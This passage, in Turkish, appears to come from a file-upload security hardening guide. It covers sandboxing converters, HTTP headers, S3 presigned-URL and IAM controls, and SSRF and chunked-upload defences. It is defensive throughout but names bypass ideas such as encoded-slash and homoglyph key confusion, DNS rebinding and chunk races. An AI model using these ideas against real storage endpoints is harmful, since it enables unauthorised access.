  - Görsel/Doküman dönüştürücülerini sandbox'a al: Ghostscript, ImageMagick ve HEIC kütüphanelerini 0-day'ları sınırlamak için seccomp, Firejail veya bubblewrap altında çalıştır.
  - Tedarik Zinciri Hijyeni: görsel/doküman işleme bağımlılıklarını SBOM (örn. Syft) ile takip et ve Dependabot veya Renovate ile otomatik güncellemeleri etkinleştir.

- **Dosya Yükleme En İyi Uygulamalarını Uygula**:
  - Yükleme boyut limitleri koy
  - Malware taraması uygula
  - Rastgele, tahmin edilemez dosya adları kullan
  - Dosya yollarını directory traversal'e karşı doğrula

- **Bağlama Özgü Kontroller**:
  - Görsel yüklemeleri: Boyutları doğrula ve yeniden sıkıştır
  - Doküman yüklemeleri: PDF veya başka güvenli bir formata dönüştür
  - Kod yüklemeleri: Sandbox yürütme ortamı veya sıkı doğrulama/linting uygula

- **HTTP Header'ları**:
  - İndirilen dosyalarda indirme diyalogunu zorlamak için `Content-Disposition: attachment; filename="user_safe_filename.ext"` ayarla.
  - Tarayıcının bildirilen içerik tipinden MIME-sniffing yapmasını önlemek için `X-Content-Type-Options: nosniff` ayarla.

### Bulut / Object-Storage Yükleme Kontrol Listesi

- **Kısa TTL (≤ 60 sn)** ve **tek kullanımlık** semantiğine sahip presigned URL'ler kullan.
- Post-scan üzerine yazmayı önlemek için `bucket-owner-enforced` ACL veya **Object Lock** zorunlu kıl.
- Presigned PUT'larda **server-side encryption** header'ları gerektir (örn. `x-amz-server-side-encryption`).
- Yüklemeler için kullanılan IAM rolünü yalnızca **PutObject** ile sınırla; `GetObject` ve `DeleteObject` gerekli değilse reddet.
- Object key'i yükleme sonrasında backend'de doğrula; `../` veya kontrol karakteri içeren key'leri reddet.
- Yüklemeleri işleyen compute işçilerinde **IMDSv2** zorunlu kıl ve SSRF pivotlarını hafifletmek için egress'i sınırla.

### Bulut/Object Storage İleri

- Presigned POST politikaları: policy `conditions`'ın `content-type`, boyut ve key prefix zorladığını doğrula; işlenme anında gerçek `Content-Type` farklıysa yüklemeyi reddet.
- ETag/MD5 kontrollerini hesapla; uyumsuz `Content-MD5` değerlerini reddet; çok parçalı yüklemelerde S3 multipart ETag semantiğine dikkat.
- Yeni yüklenen objeleri yayınlamadan önce tara ve karantinaya al; üzerine yazmayı Object Lock ile engelle; ayrı, read-only bir bucket üzerinden yayınla.
- Key confusion önle: salt ön ek allowlist'larını atlayabilecek `%2f`, unicode homoglif veya gizli dot segmentli key'lere izin verme.
- CDN/görsel hattı: uzak URL kaynaklarını devre dışı bırak veya allowlist'lı domainlere DNS pinning ile sınırla; metadata'yı temizle ve yeniden kodla.
- Presigned URL'lerde V4 imza katılığını zorunlu kıl; policy'de olmayan header'ları reddet; erişimde süre bitimini doğrula.

### Parçalı/Akışlı (Chunked/Streaming) ve CDN/Görsel Hatları

- HTTP chunked smuggling: proxy'ler tam doğrulamadan önce backend'e parçaları iletebilir; backend'lerin tam alımdan sonra nihai dosyayı doğrulamasını garanti et.
- Paralel/çok parçalı chunk yarışları: sunucunun tüm doğrulamalar tamamlanana kadar yüklemeleri karantina yolunda tuttuğunu doğrula; geçici konumlardan doğrudan okumayı reddet.
- `?url=` kaynaklı görsel hatlarını SSRF olarak değerlendir; özel IP'leri, localhost'u ve metadata endpoint'lerini engelle; DNS rebinding korumalarını zorunlu kıl.
